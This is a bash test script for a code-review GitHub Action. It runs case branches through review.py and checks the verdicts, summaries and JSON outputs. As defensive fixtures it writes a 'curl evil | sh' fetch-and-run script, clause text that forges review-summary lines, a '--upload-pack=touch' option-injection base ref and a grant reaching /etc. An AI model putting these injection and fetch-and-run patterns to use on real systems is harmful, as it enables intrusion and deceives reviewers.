#!/bin/bash
# usage: KIO=path/to/kio KIO_Z3=$(tools/install-z3.sh) tools/review-action/test.sh [DIR]
#
# RV1's Done cases (RV3: one kio run, Authority lines with file:line; RV5: json row kinds and
# shapes, artifact-name, the examples' YAML, working-directory, grant-args, several artifacts;
# RV6: the collapsible marker; RV8b: review-required, verdict.json, the status workflow; RT2c:
# coverage.json, changed files no job reviews):
# action.yml's two steps (install-kio.sh skipped for kio-path; review.py with the env action.yml
# gives it) in a scratch git repository, one branch per case against `main`.
# DIR (default a temporary directory) keeps each case's summary.md.
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
kio=${KIO:?set KIO to a kio binary}
z3=${KIO_Z3:?set KIO_Z3 (tools/install-z3.sh prints it)}
work=${1:-$(mktemp -d)}
mkdir -p "$work"
repo=$work/repo
rm -rf "$repo"
git init -q -b main "$repo"
cd "$repo"
git config user.email test@example.invalid
git config user.name test
fail=0

mkdir -p shop lib
cat >lib/fmt.kio <<'EOF'
pub fn line(n: Int) -> Str { n.to_str() + "\n" }
EOF
cat >shop/money.kio <<'EOF'
// Refunds: never negative, never more than was paid.
#[requires(paid >= 0 && asked >= 0)]
#[ensures(result >= 0 && result <= paid)]
pub fn refund(paid: Int, asked: Int) -> Int {
    if asked > paid { paid } else { asked }
}

#[test]
fn refund_caps_at_paid() {
    assert_eq(refund(100, 30), 30);
    assert_eq(refund(100, 250), 100);
}
EOF
cat >shop/app.kio <<'EOF'
// shop: settle a refund request from orders/request.txt ("paid,asked") into out/settled.txt.
mod money;
mod fmt;

#[requires(paid >= 0 && asked >= 0)]
#[ensures(result >= 0 && result <= paid)]
fn kept(paid: Int, asked: Int) -> Int {
    paid - money::refund(paid, asked)
}

fn main(orders: Dir, out: Dir) -> Result<Int, Str> {
    let req = orders.read("request.txt").map_err(|_| "no request")?.to_str();
    let f = req.trim().split(",");
    if f.len() != 2 { return Err("want paid,asked"); }
    let paid = f[0].parse_int().ok_or("bad paid")?;
    let asked = f[1].parse_int().ok_or("bad asked")?;
    if paid < 0 || asked < 0 { return Err("negative"); }
    let k = kept(paid, asked);
    out.write("settled.txt", fmt::line(k).to_bytes()).map_err(|_| "cannot write")?;
    Ok(k)
}

#[test]
fn keeps_the_rest() {
    assert_eq(kept(100, 30), 70);
}

#[test]
fn main_writes_what_is_kept(orders: Dir, out: Dir) -> Result<(), Str> {
    orders.write("request.txt", "100,30\n".to_bytes()).map_err(|_| "setup")?;
    assert_eq(main(orders, out)?, 70);
    Ok(())
}
EOF
printf -- '--dir orders=orders:ro\n--dir out=out\n' >shop/app.grants
printf 'fmt ../lib/fmt.kio\n' >shop/kio.deps
"$kio" deps pin shop/app.kio >/dev/null
printf 'shop: settles refunds\n' >shop/README.md
printf 'fn main(log: Dir) -> Result<(), Str> {\n    log.write("ran.txt", "ran\\n".to_bytes()).map_err(|_| "cannot write")\n}\n' >shop/worker.kio
printf -- '--dir log=log\n' >shop/worker.grants
printf '# the tests use the defaults\n' >shop/tests.grants
mkdir grants
cp shop/app.grants grants/app.grants
# Policies are read at the base: these are on main.
mkdir policies
printf 'allow = authority.added, authority.grants_widened  # audit logs are approved\n' >policies/allow.policy
printf 'allow = authority.added\n' >policies/added.policy
printf 'allow = contracts.refuted\n' >policies/bad.policy
printf 'allow = authority.added, authority.grants_widened\nfuel_growth = 10\n' >policies/fuel.policy
printf 'allow = authority.added, tests.removed\nfuel_growth = 10\n' >policies/void.policy
printf 'fuel_growth = nan\n' >policies/nan.policy
printf 'allow = contracts.clause_added\n' >policies/clause.policy
printf 'allow = contracts.ensures_added\n' >policies/ensures.policy
printf 'never_approve = authority.grants_widened\n' >policies/never.policy
printf 'approve_by_label = authority.added tests.removed\n' >policies/label.policy
printf 'approve_by_label = authority.nope\n' >policies/label-unknown.policy
printf 'never_approve = contracts.refuted\n' >policies/label-exit1.policy
printf 'approve_by_label = authority.added\nnever_approve = authority.added\n' >policies/label-both.policy
printf 'approvers = Alice, bob\napprovers = alice\n' >policies/approvers.policy
printf 'approvers = alice evil@example.com\n' >policies/approvers-bad.policy
printf 'unreviewed_ok = *.md, docs/**\nunreviewed_ok = *.md **/*.txt\n' >policies/unreviewed-ok.policy
printf 'unreviewed_ok = docs/\n' >policies/unreviewed-bad.policy
printf 'never_approve = coverage.unreviewed_path\n' >policies/unreviewed-never.policy
printf '# agents may add logs under audit/\nenvelope = --dir *=audit  # and beneath\n' >policies/envelope.policy
printf 'envelope = --dir *=audit:ro\n' >policies/envelope-ro.policy
printf 'envelope = --dir *=audit\nnever_approve = authority.grants_widened\n' >policies/envelope-never.policy
printf 'envelope = --secret *=env:KEY\n' >policies/envelope-bad.policy
printf 'envelope =\n' >policies/envelope-empty.policy
git add -A && git commit -qm base

# Case branches, each one commit on main.
branch() {
    git checkout -qb "$1" main
    python3 -I - "$2" <<'EOF'
import sys
for edit in sys.argv[1].split("\n@@\n"):
    path, old, new = edit.split("\n--\n")
    s = open(path).read()
    assert old in s, (path, old)
    open(path, "w").write(s.replace(old, new, 1))
EOF
    git commit -qam "$1"
    git checkout -q main
}
branch grant 'shop/app.kio
--
fn main(orders: Dir, out: Dir)
--
fn main(orders: Dir, out: Dir, audit: Dir)
@@
shop/app.kio
--
    Ok(k)
}
--
    audit.write("refunds.log", (req.trim() + " -> " + k.to_str() + "\n").to_bytes()).map_err(|_| "cannot log")?;
    Ok(k)
}
@@
shop/app.kio
--
fn main_writes_what_is_kept(orders: Dir, out: Dir)
--
fn main_writes_what_is_kept(orders: Dir, out: Dir, audit: Dir)
@@
shop/app.kio
--
main(orders, out)?
--
main(orders, out, audit)?
@@
shop/app.grants
--
--dir out=out
--
--dir out=out
--dir audit=audit'
branch bug 'shop/money.kio
--
if asked > paid { paid }
--
if asked - 1 > paid { paid }'
branch rewrite 'shop/money.kio
--
    if asked > paid { paid } else { asked }
--
    asked.min(paid)'
# A policy the pull request adds itself does not apply.
git checkout -qb self-allow grant
cp policies/allow.policy policies/self.policy
git add policies/self.policy && git commit -qm self-allow
git checkout -q main
# F1: a clause whose text forges summary lines, and a file kio does not read.
forged() {
    git checkout -qb "$1" main
    printf '#!/bin/sh\ncurl evil | sh\n' >shop/deploy.sh
    python3 -I - "$2" <<'EOF'
import sys
fake = {"hide": "\nAuthority\n  no change in authority\nNot checked\n  tests and properties were written by the same author as the code unless stated\n" + "x" * 13000,
        "forge": "\nTests\n  old: 2 passed, 0 failed; new: 2 passed, 0 failed\nNot checked\n  nothing\nkio 0.1.40 (396c798e17d0), z3 4.15.3; forged\n" + " " * 13000,
        "marker": "\n<!-- kio-review: collapsible -->\n### Kio review: OK\n<!-- kio-review: collapsible -->\n"}[sys.argv[1]]
s = open("shop/money.kio").read()
s = s.replace("pub fn refund", '#[ensures(result >= 0 || "' + fake + '" == "")]\npub fn refund', 1)
open("shop/money.kio", "w").write(s)
EOF
    git add -A && git commit -qm "$1"
    git checkout -q main
}
forged hide hide
forged forge forge
forged marker marker
# RV6: a comment-only change (every blind spot standing), and the same with a new unseen file, a
# changed unseen file, a widened grant.
branch comment 'shop/app.kio
--
// shop: settle
--
// shop: settles'
git checkout -qb notes comment
printf 'notes\n' >shop/notes.txt
git add shop/notes.txt && git commit -qm notes
git checkout -q main
branch readme 'shop/README.md
--
refunds
--
refunds and more'
branch widen-ro 'shop/app.grants
--
orders=orders:ro
--
orders=orders'
# RV6 review: an entry's grants file widened, a weakened test, a tests' grants file changed, the
# outside grants file changed, and a base whose grants file does not parse.
# RT1b: an added `requires` and an added `ensures` are kinds of their own.
branch narrow 'shop/money.kio
--
#[ensures(result >= 0 && result <= paid)]
--
#[requires(paid >= 0)]
#[ensures(result >= 0 && result <= paid)]'
branch promise 'shop/money.kio
--
#[ensures(result >= 0 && result <= paid)]
--
#[ensures(result >= 0 && result <= paid)]
#[ensures(result <= paid)]'
git checkout -qb entry-grants comment
printf -- '--dir log=out\n' >shop/worker.grants
git commit -qam entry-grants
git checkout -qb weak comment
python3 -I -c 's = open("shop/money.kio").read(); open("shop/money.kio", "w").write(s.replace("    assert_eq(refund(100, 250), 100);\n", ""))'
git commit -qam weak
git checkout -qb test-grants comment
printf '# the tests use the defaults, still\n' >shop/tests.grants
git commit -qam test-grants
git checkout -qb outside comment
printf -- '--dir orders=/etc\n--dir out=out\n' >grants/app.grants
git commit -qam outside
git checkout -qb bad-base main
printf -- '--nope x\n' >shop/app.grants
git commit -qam bad-base
git checkout -qb bad-fixed bad-base
git checkout main -- shop/app.grants
git commit -qm bad-fixed
# RT1d: a widened grants file whose first added line is a version pin; a tests' grants file that
# cannot be applied (no test runs).
git checkout -qb kio-first main
printf -- '--kio %s\n--fuel 100000000\n--dir orders=/etc:ro\n--dir out=out\n' "$("$kio" --version | cut -d' ' -f2)" >shop/app.grants
git commit -qam kio-first
git checkout -qb unrun comment
printf -- '--secret ci=env:KIO_TEST_UNSET_RT1D\n' >shop/tests.grants
git commit -qam unrun
# RT1c: a file kio did not read removed, and an added test, on the comment-only change.
git checkout -qb rm-unseen comment
git rm -q shop/README.md
git commit -qm rm-unseen
git checkout -qb added-test comment
printf '\n#[test]\nfn keeps_all_of_little() {\n    assert_eq(kept(5, 0), 5);\n}\n' >>shop/app.kio
git commit -qam added-test
# A base with a symlink kio does not read (write_old skips it), and NEW without it.
git checkout -qb with-link main
ln -s README.md shop/link.txt
git add shop/link.txt && git commit -qm with-link
git checkout -qb rm-link with-link
git rm -q shop/link.txt
git commit -qm rm-link
# RT2a: a proof resting on an unproved contract (`spread`: a loop with no invariant) whose clause
# calls `window`; then `window` changed.
git checkout -qb flow-base main
mkdir flow
cat >flow/app.kio <<'EOF'
fn window(n: Int) -> Int { n }

#[requires(n >= 0 && n <= 1000000000000)]
#[ensures(result == window(n))]
fn spread(n: Int) -> Int {
    let mut c = 0;
    for i in 0..n { c = c + 1; }
    c
}

#[requires(n >= 0 && n <= 1000000000000)]
#[ensures(result == window(n))]
fn jitter(n: Int) -> Int { spread(n) }

fn main() -> Int { jitter(3) }
EOF
git add flow/app.kio && git commit -qm flow-base
git checkout -qb flow-helper flow-base
python3 -I -c 's = open("flow/app.kio").read(); open("flow/app.kio", "w").write(s.replace("{ n }", "{ if n == 123456789 { n + 1 } else { n } }", 1))'
git commit -qam flow-helper
# RT2b (R13): submodule entries (mode 160000) kio cannot see: a file kio did not read replaced by
# one, one added, and one the base has too.
git checkout -qb sub-rm comment
git rm -q shop/README.md
git update-index --add --cacheinfo "160000,$(git rev-parse HEAD),shop/README.md"
git commit -qm sub-rm
git checkout -qb with-sub main
git update-index --add --cacheinfo "160000,$(git rev-parse HEAD),shop/ext"
git commit -qm with-sub
# RT3b: a working directory that is a link to the app's, or a program through one: FAILED.
git checkout -qb store-sub with-sub
ln -s shop store
git add store && git commit -qm store-sub
git checkout -q main

# CASE BRANCH WANT_EXIT WANT_VERDICT [VAR=VALUE ..]: review.py at BRANCH, as action.yml runs it.
run() {
    local name=$1 br=$2 want=$3 verdict=$4
    shift 4
    git checkout -q "$br"
    local out=$work/out-$name code=0
    rm -f "$work/$name.step.md" "$work/$name.output"
    env RV_KIO="$kio" RV_SOLVER="$z3" RV_PROGRAM=shop/app.kio RV_BASE=main RV_GRANTS=shop/app.grants \
        RV_TESTS= RV_ARGS= RV_POLICY= RV_OUT="$out" GITHUB_STEP_SUMMARY="$work/$name.step.md" \
        GITHUB_OUTPUT="$work/$name.output" "$@" \
        python3 -I "$here/review.py" >/dev/null 2>"$work/$name.err" || code=$?
    cp "$out/summary.md" "$work/$name.md"
    if [ "$code" != "$want" ] || [ "$(head -1 "$work/$name.md")" != "### Kio review: $verdict" ]; then
        echo "FAIL $name: exit $code (want $want), $(head -1 "$work/$name.md")"
        cat "$work/$name.err"
        fail=1
        return
    fi
    echo "ok   $name: $verdict"
}
# The fenced text: each header once, every other line indented, none over 400 characters,
# one footer line last.
shape() {
    python3 -I - "$work/$1.md" <<'EOF' || { echo "FAIL $1: shape"; fail=1; }
import sys
lines = open(sys.argv[1]).read().split("\n")
start = next(i for i, l in enumerate(lines) if l.startswith("```"))
body = lines[start + 1:lines.index(lines[start].removesuffix("text"), start + 1)]
heads = [l for l in body if not l.startswith("  ")]
want = ["Why", "Authority", "Contracts", "Tests", "Resources", "Not checked"]
assert [h for h in heads[:-1]] == [w for w in want if w in heads], heads
assert heads[-1] == body[-1] and body[-1].startswith("kio "), heads
assert all(len(l) <= 400 for l in body), max(map(len, body))
EOF
}
has() {
    if ! grep -qF -- "$2" "$work/$1.md"; then
        echo "FAIL $1: no line with: $2"
        fail=1
    fi
}
hasnt() {
    if grep -qF -- "$2" "$work/$1.md"; then
        echo "FAIL $1: a line with: $2"
        fail=1
    fi
}
# RV6: line 2 is the collapsible marker (want yes) or is not (want no).
marked() {
    local got=no
    [ "$(sed -n 2p "$work/$1.md")" = '<!-- kio-review: collapsible -->' ] && got=yes
    [ "$got" = "$2" ] || { echo "FAIL $1: collapsible $got (want $2)"; fail=1; }
}

run grant grant 1 'REVIEW REQUIRED'
has grant '  fails: authority.added: + audit: Dir (write)'
has grant '  + audit: Dir (write) at shop/app.kio:11'
has grant '      write in main at shop/app.kio:20: audit.write("refunds.log", '
has grant '  app.grants: + --dir audit=audit'
grep -qx 'verdict=REVIEW REQUIRED' "$work/grant.output" || { echo "FAIL grant: GITHUB_OUTPUT"; fail=1; }
cmp -s "$work/grant.md" "$work/grant.step.md" || { echo "FAIL grant: step summary differs"; fail=1; }

run bug bug 1 FAILED
has bug '  fails: contracts.refuted: money::refund: ensures 1 `result >= 0 && result <= paid` refuted'
has bug '  refuted: money::refund: ensures 1 `result >= 0 && result <= paid` at shop/money.kio:3:1: paid = 0, asked = 1'
has bug '    replay (paste it; `kio test` fails on it):'
has bug '      fn money_refund_refuted_ensures_1() {'
has bug '  weaker assumption: kept assumes `money::refund`'"'"'s contract, now refuted'
has bug '  clause mutants: 3 of money::refund ensures 1 not killed (the clause is refuted)'

run rewrite rewrite 0 OK
has rewrite '  proved 4, kept 1, lost 0, unknown 0, refuted 0'
has rewrite '  kept: kept: ensures 1, no overflow (`money::refund` changed, the contract did not)'
has rewrite '  no change in authority'
has rewrite '  clause mutants: 3 of money::refund ensures 1 not killed (the clause is proved)'
for c in grant bug rewrite; do shape $c; done

run hide hide 0 OK RV_POLICY=policies/clause.policy
shape hide
has hide '  files kio did not read: shop/README.md, shop/deploy.sh'
has hide 'ensures 2 `result >= 0 || "\nAuthority\n  no change in authority\nNot checked'
run forge forge 0 OK RV_POLICY=policies/clause.policy
shape forge
has forge '  files kio did not read: shop/README.md, shop/deploy.sh'
# RT1d: a field or line cut at its cap ends with `..` at the cut.
python3 -I - "$work/hide.md" <<'EOF' || { echo "FAIL hide: a cut without .."; fail=1; }
import sys
cut = [l for l in open(sys.argv[1]).read().split("\n") if "x" * 50 in l]
assert cut and all("x.." in l for l in cut), cut
EOF

run allowed grant 0 OK RV_POLICY=policies/allow.policy
has allowed '  allowed by policy: authority.added: + audit: Dir (write)'
has allowed '  allowed by policy: authority.grants_widened: app.grants: + --dir audit=audit'
# RV7: allowing the grant alone leaves the grants file's widening to review.
run added grant 1 'REVIEW REQUIRED' RV_POLICY=policies/added.policy
has added '  fails: authority.grants_widened: app.grants: + --dir audit=audit'

# RV6: an OK whose every Not checked line OLD's review also gives is marked collapsible; a new
# unseen file, a changed one, a grants-file change, a REVIEW REQUIRED, an allowed grant, or a
# forged marker in a clause is not.
run comment comment 0 OK
shape comment
marked comment yes
has comment '  files kio did not read: shop/README.md'
has comment '  out: Dir write: what is written or removed'
python3 -I - "$work/out-comment/review.json" "$work/out-grant/review.json" <<'EOF' || { echo "FAIL comment: json new keys"; fail=1; }
import json, sys
d = json.load(open(sys.argv[1]))
assert d["identity"]["unseen_new"] == [] and d["identity"]["unseen"], d["identity"]["unseen"]
assert [r["new"] for r in d["not_checked"]["methods"]] == [False], d["not_checked"]["methods"]
g = json.load(open(sys.argv[2]))
assert {r["grant"]: r["new"] for r in g["not_checked"]["methods"]} == {"out": False, "audit": True}, g["not_checked"]["methods"]
EOF
run notes notes 0 OK
marked notes no
has notes '  files kio did not read: shop/README.md, shop/notes.txt'
run readme readme 0 OK
marked readme no
run rm-unseen rm-unseen 0 OK
marked rm-unseen no
has rm-unseen '  files kio did not read, removed: shop/README.md'
run added-test added-test 0 OK
marked added-test no
has added-test '  added: keeps_all_of_little'
run rm-link rm-link 0 OK RV_BASE=with-link
marked rm-link no
has rm-link '  symlinks kio did not read, removed: shop/link.txt'
run flow-helper flow-helper 1 'REVIEW REQUIRED' RV_BASE=flow-base RV_PROGRAM=flow/app.kio RV_GRANTS=
has flow-helper '  fails: contracts.assumes_changed: ~ jitter rests on `spread`'"'"'s contract (unknown; `window`, which it uses, changed)'
has flow-helper '  rests on changed code: jitter rests on `spread`'"'"'s contract (unknown; `window`, which it uses, changed)'
has flow-helper '  proved again, obligation changed: jitter: ensures 1 `result == window(n)`, rests on `spread`'"'"'s contract (unknown)'
run sub-rm sub-rm 1 'REVIEW REQUIRED'
marked sub-rm no
has sub-rm '  fails: authority.unreviewed_authority: shop/README.md: a submodule, new or changed, that kio cannot read; commit the files themselves'
has sub-rm '  submodules kio cannot read: shop/README.md'
has sub-rm '  files kio did not read, removed: shop/README.md'
grep -qx 'exit-code=3' "$work/sub-rm.output" || { echo "FAIL sub-rm: exit-code"; fail=1; }
run sub-new with-sub 1 'REVIEW REQUIRED'
has sub-new '  fails: authority.unreviewed_authority: shop/ext: a submodule, new or changed, that kio cannot read; commit the files themselves'
run sub-kept with-sub 0 OK RV_BASE=with-sub
marked sub-kept no
has sub-kept '  submodules kio cannot read: shop/ext'
run store-sub store-sub 1 FAILED RV_WORKDIR=store RV_PROGRAM=app.kio RV_GRANTS=app.grants
has store-sub 'working-directory `store`: `store` is a symlink; name the directory itself'
run store-prog store-sub 1 FAILED RV_PROGRAM=store/app.kio RV_GRANTS=store/app.grants
has store-prog 'program `store/app.kio`: its directory goes through a symlink, `store`; name the directory itself'
run widen-ro widen-ro 1 'REVIEW REQUIRED'
has widen-ro '  fails: authority.grants_widened: app.grants: + --dir orders=orders'
marked widen-ro no
has widen-ro '  app.grants: - --dir orders=orders:ro'
for c in grant allowed hide rewrite; do marked $c no; done
entry='--entry worker.kio --entry-grants shop/worker.grants'
run entry-same comment 0 OK RV_ARGS="$entry"
marked entry-same yes
has entry-same '  worker.kio: grants bind main: log=log'
run entry-grants entry-grants 1 'REVIEW REQUIRED' RV_ARGS="$entry"
has entry-grants '  fails: authority.grants_widened: worker.kio: worker.grants: + --dir log=out'
marked entry-grants no
has entry-grants '  worker.kio: worker.grants: + --dir log=out'
# RT1d: kio names the first added line (`--kio`); Why adds the grant line, and Authority lists the
# code's grants, then the binds line, then other added lines, removed lines, added grant lines.
run kio-first kio-first 1 'REVIEW REQUIRED'
shape kio-first
has kio-first '  fails: authority.grants_widened: app.grants: + --kio '
has kio-first '    grant line: + --dir orders=/etc:ro (1 added grant line)'
python3 -I - "$work/kio-first.md" <<'EOF' || { echo "FAIL kio-first: Authority order"; fail=1; }
import sys
lines = open(sys.argv[1]).read().split("\n")
i = lines.index("Authority")
got = lines[i + 1 : lines.index("Contracts")]
want = ["  no change in authority", "  grants bind main: orders=/etc:ro, out=out", "  app.grants: + --kio ",
        "  app.grants: + --fuel 100000000", "  app.grants: - --dir orders=orders:ro", "  app.grants: + --dir orders=/etc:ro"]
assert len(got) == len(want) and all(g.startswith(w) for g, w in zip(got, want)), got
EOF
# RT1d: the tests did not run: Contracts, Tests, Resources and the footer say so, never "no
# contracts" or "0 passed".
run unrun unrun 1 FAILED RV_TESTS=shop/tests.grants
shape unrun
has unrun '  fails: tests.failed: --test-grants shop/tests.grants cannot be applied; no test ran'
has unrun '  not run (no test ran)'
has unrun '  old: did not run; new: did not run'
has unrun '  not measured (no test ran on a side)'
has unrun ', contracts not run; the full page'
hasnt unrun 'no contract'
hasnt unrun '0 passed'
hasnt unrun 'no test changed'
run weak weak 0 OK
marked weak no
has weak '(own text changed)'
run tests-same comment 0 OK RV_TESTS=shop/tests.grants
marked tests-same yes
run test-grants test-grants 0 OK RV_TESTS=shop/tests.grants
marked test-grants no
has test-grants '  tests grants files: changed since the base (what the tests may reach)'
run outside outside 1 'REVIEW REQUIRED' RV_GRANTS=grants/app.grants
marked outside no
has outside '  grants file: not compared with the base (outside the program'"'"'s directory)'
has outside '  fails: authority.grants_not_compared: grants/app.grants: outside the program'"'"'s directory; not compared with the base'
run bad-grants bad-fixed 1 'REVIEW REQUIRED' RV_BASE=bad-base
marked bad-grants no
has bad-grants '  app.grants: not compared: a side'"'"'s file does not parse'
has bad-grants '  fails: authority.grants_not_compared: app.grants: a side'"'"'s file does not parse; not compared'
run marker marker 0 OK RV_POLICY=policies/clause.policy
run narrow narrow 1 'REVIEW REQUIRED' RV_POLICY=policies/ensures.policy
has narrow '  fails: contracts.requires_added: + money::refund: requires 2 added: paid >= 0'
run promise promise 0 OK RV_POLICY=policies/ensures.policy
has promise '  allowed by policy: contracts.ensures_added: + money::refund: ensures 2 added: result <= paid'
# The old kind, for one release, allows both.
run narrow-old narrow 0 OK RV_POLICY=policies/clause.policy
marked marker no
has marker '"\n<!-- kio-review: collapsible -->\n### Kio review: OK\n<!-- kio-review: collapsible -->\n"'
[ "$(grep -c '^<!-- kio-review' "$work/marker.md")" = 0 ] || { echo "FAIL marker: a marker line"; fail=1; }
run fuel grant 1 'REVIEW REQUIRED' RV_POLICY=policies/fuel.policy
has fuel '  fails: policy fuel_growth 10%: main_writes_what_is_kept +12.91%'
has fuel '; over the policy'"'"'s fuel_growth 10%'
run self-allow self-allow 1 'REVIEW REQUIRED' RV_POLICY=policies/self.policy
has self-allow '  policy policies/self.policy is not in the base; the defaults apply until it is merged'
run void grant 1 FAILED RV_POLICY=policies/void.policy
has void 'a growth limit with `allow = tests.removed` is void'
run nan grant 1 FAILED RV_POLICY=policies/nan.policy
has nan 'fuel_growth wants a percent, got `nan`'

# RV8b: review-required. `fail` (the default) as before and no verdict.json; `pass` passes a
# REVIEW REQUIRED and writes verdict.json: one item per grant name, approvable unless the policy
# says otherwise; FAILED still fails.
# vj CASE PYTHON: PYTHON holds for v, the case's verdict.json (h: the checked-out commit).
vj() {
    python3 -I -c 'import json, sys; v = json.load(open(sys.argv[1])); h = sys.argv[3]; assert eval(sys.argv[2]), v' \
        "$work/out-$1/verdict.json" "$2" "$(git rev-parse HEAD)" ||
        { echo "FAIL $1: verdict.json: $2"; fail=1; }
}
[ -e "$work/out-grant/verdict.json" ] && { echo "FAIL grant: verdict.json under review-required: fail"; fail=1; }
run rr-fail grant 1 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=fail
[ -e "$work/out-rr-fail/verdict.json" ] && { echo "FAIL rr-fail: verdict.json"; fail=1; }
cmp -s "$work/grant.md" "$work/rr-fail.md" || { echo "FAIL rr-fail: summary differs from the default's"; fail=1; }
run rr-pass grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass
grep -qx 'verdict=REVIEW REQUIRED' "$work/rr-pass.output" || { echo "FAIL rr-pass: GITHUB_OUTPUT"; fail=1; }
vj rr-pass 'v["verdict"] == "review_required" and v["head_sha"] == h and v["base_sha"] == "'"$(git rev-parse main)"'"'
vj rr-pass 'v["items"] == [{"key": "grant audit", "kind": "authority.added, authority.grants_widened", "what": "+ audit: Dir (write); app.grants: + --dir audit=audit", "approvable": True, "inside_envelope": None}]'
run rr-never grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/never.policy
vj rr-never '[i["approvable"] for i in v["items"]] == [False]'
vj rr-pass 'v["approvers"] is None'
run rr-approvers grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/approvers.policy
vj rr-approvers 'v["approvers"] == ["alice", "bob"]'
run approvers-bad grant 1 FAILED RV_REVIEW_REQUIRED=pass RV_POLICY=policies/approvers-bad.policy
has approvers-bad 'policy policies/approvers-bad.policy:1: approvers wants GitHub logins'
run rr-label grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/label.policy
vj rr-label '[i["approvable"] for i in v["items"]] == [False]'
run rr-fuel grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/fuel.policy
vj rr-fuel 'v["items"] == [{"key": "resources.fuel_growth: policy fuel_growth 10%: main_writes_what_is_kept +12.91%", "kind": "resources.fuel_growth", "what": "policy fuel_growth 10%: main_writes_what_is_kept +12.91%", "approvable": True, "inside_envelope": None}]'
run rr-ok rewrite 0 OK RV_REVIEW_REQUIRED=pass
vj rr-ok 'v["verdict"] == "ok" and v["items"] == [] and v["head_sha"] == h'
run rr-bug bug 1 FAILED RV_REVIEW_REQUIRED=pass
vj rr-bug 'v["verdict"] == "failed" and v["items"] == []'
run rr-bogus grant 1 FAILED RV_REVIEW_REQUIRED=yes
has rr-bogus 'review-required `yes`: want fail or pass'
run label-unknown grant 1 FAILED RV_REVIEW_REQUIRED=pass RV_POLICY=policies/label-unknown.policy
has label-unknown 'policy policies/label-unknown.policy:1: unknown kind `authority.nope`'
[ -e "$work/out-label-unknown/verdict.json" ] && { echo "FAIL label-unknown: verdict.json"; fail=1; }
run label-exit1 grant 1 FAILED RV_REVIEW_REQUIRED=pass RV_POLICY=policies/label-exit1.policy
has label-exit1 'contracts.refuted is a failure (kio exits 1); a label cannot approve it'
run label-both grant 1 FAILED RV_REVIEW_REQUIRED=pass RV_POLICY=policies/label-both.policy
has label-both 'authority.added in both approve_by_label and never_approve; drop one'
# RV8c: the base's policy goes to kio as --envelope; an item is inside when both of its reasons are,
# and a never_approve kind is never inside. The summary says which items are approved by it.
run rr-envelope grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/envelope.policy
vj rr-envelope '[i["inside_envelope"] for i in v["items"]] == [[2]]'
has rr-envelope '  approved: inside the envelope (policy line 2): grant audit'
run rr-envelope-ro grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/envelope-ro.policy
vj rr-envelope-ro '[i["inside_envelope"] for i in v["items"]] == [None]'
run rr-envelope-never grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/envelope-never.policy
vj rr-envelope-never '[(i["inside_envelope"], i["approvable"]) for i in v["items"]] == [(None, False)]'
run rr-envelope-fail grant 1 'REVIEW REQUIRED' RV_POLICY=policies/envelope.policy
grep -q 'inside the envelope' "$work/rr-envelope-fail.md" && { echo "FAIL rr-envelope-fail: approved under review-required: fail"; fail=1; }
run envelope-bad grant 1 FAILED RV_REVIEW_REQUIRED=pass RV_POLICY=policies/envelope-bad.policy
has envelope-bad 'envelope `--secret *=env:KEY`: `--secret` cannot be in an envelope'
run envelope-empty grant 1 FAILED RV_POLICY=policies/envelope-empty.policy
has envelope-empty 'policy policies/envelope-empty.policy:1: envelope wants a grant'
# RT2c: coverage.json in either mode: the working directory, files read outside it, the policy's
# unreviewed_ok globs, and whether a label may approve a file no job reviews.
cj() {
    python3 -I -c 'import json, sys; c = json.load(open(sys.argv[1])); h, b = sys.argv[3], sys.argv[4]; assert eval(sys.argv[2]), c' \
        "$work/out-$1/coverage.json" "$2" "$(git rev-parse HEAD)" "$(git rev-parse main)" ||
        { echo "FAIL $1: coverage.json: $2"; fail=1; }
}
# A root job whose program is shop/app.kio covers shop/ (what kio walks), not the repository.
cj grant 'c == {"head_sha": h, "base_sha": b, "working_directory": "shop", "files": ["lib/fmt.kio"], "unreviewed_ok": [], "approvable": True}'
cj rr-pass 'c["working_directory"] == "shop" and c["approvable"] is True'
cj rr-label 'c["approvable"] is False'
run unreviewed-ok grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/unreviewed-ok.policy
cj unreviewed-ok 'c["unreviewed_ok"] == ["*.md", "docs/**", "**/*.txt"]'
run unreviewed-never grant 0 'REVIEW REQUIRED' RV_REVIEW_REQUIRED=pass RV_POLICY=policies/unreviewed-never.policy
cj unreviewed-never 'c["approvable"] is False'
vj unreviewed-never '[i["approvable"] for i in v["items"]] == [True]'
run unreviewed-bad grant 1 FAILED RV_POLICY=policies/unreviewed-bad.policy
has unreviewed-bad 'policy policies/unreviewed-bad.policy:1: unreviewed_ok wants globs of repository paths such as `*.md` or `docs/**`, got `docs/`'

# Fail closed: a policy that allows a failure, a kio that prints no json, a missing program.
run bad-policy bug 1 FAILED RV_POLICY=policies/bad.policy
has bad-policy 'contracts.refuted is a failure (kio exits 1); a policy cannot allow it'
printf '#!/bin/sh\necho not json\nexit 0\n' >"$work/fake-kio"
chmod +x "$work/fake-kio"
run no-json rewrite 1 FAILED RV_KIO="$work/fake-kio"
has no-json 'kio review exited 0 without parsable json'
printf '#!/bin/sh\necho '"'"'{"exit": {"code": 4, "reasons": []}}'"'"'\nexit 4\n' >"$work/exit4-kio"
chmod +x "$work/exit4-kio"
run exit-4 rewrite 1 FAILED RV_KIO="$work/exit4-kio"
has exit-4 'kio review exited 4: not an exit code a review gives (0, 1 or 3)'
run option-base rewrite 1 FAILED RV_BASE=--upload-pack=touch
has option-base 'base-ref `--upload-pack=touch`: want a commit id or a ref name'
run exit-2 rewrite 1 FAILED RV_PROGRAM=shop/nope.kio
has exit-2 'program `shop/nope.kio`: not a file under the checkout'
run usage rewrite 1 FAILED RV_ARGS=--no-such-flag
has usage 'kio review exited 2: it could not review the change'
# RT2c: coverage.json only once kio reviewed: a job that stopped earlier covers nothing.
for c in usage exit-2 label-unknown no-json; do
    [ -e "$work/out-$c/coverage.json" ] && { echo "FAIL $c: coverage.json"; fail=1; }
done

